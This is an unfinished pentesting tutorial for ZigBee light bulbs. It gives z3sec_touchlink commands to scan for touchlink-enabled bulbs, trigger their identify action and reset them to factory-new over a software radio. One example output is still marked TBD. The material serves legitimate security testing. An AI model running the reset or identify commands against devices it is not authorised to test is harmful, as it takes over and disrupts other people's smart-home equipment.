[UNDER CONSTRUCTION]

In the following, we present instructions to pentest ZigBee-certified light bulbs. We assume the usage of an USRP as radio transceiver. If you are using a KillerBee radio, please substitute `--sdr` with `--kb \dev\ttyUSB0`.

## Setup

First of all, connect the USRP to your host computer. To check if the USRP is connected correctly, run following command:

`$ uhd_find_devices`

The output should look like this:

```
--------------------------------------------------
-- UHD Device 0
--------------------------------------------------
Device Address:
    type: b200
    name: MyB200
    serial: 30DCE93
    product: B200
```

## Scan for Bulbs in the Touchlink Range

Scan all ZigBee channels for touchlink-enabled devices:

`z3sec_touchlink --sdr -c all scan`

If you find a touchlink-enabled device, the output looks similar to the following:

TBD

Alternatively, you can scan just specific channels (e.g., channel 20) via:

`z3sec_touchlink --sdr -c 20 scan`

If you cannot find touchlink-enabled devices, try the following:
* Check if the touchlink-enabled device is supplied with power
* Move the radio transeiver closer (less than a meter) to the target
* Experiment with different TX gain and antenna settings
* Repeat the scan multiple times

## Trigger the Identify Action

To trigger the identify action of a touchlink-enabled device, please run following command:

`z3sec_touchlink --sdr -c 20 identify -d 15`

This command scans for devices on channel 20, and if a target was found, triggers the identify action for 15 seconds.

## Reset Device to Factory-New

To reset a touchlink-enabled device to factory new, please run following command:

`z3sec_touchlink --sdr -c 20 reset`

This command scans for devices on channel 20, and if a target was found, resets the device to factory-new.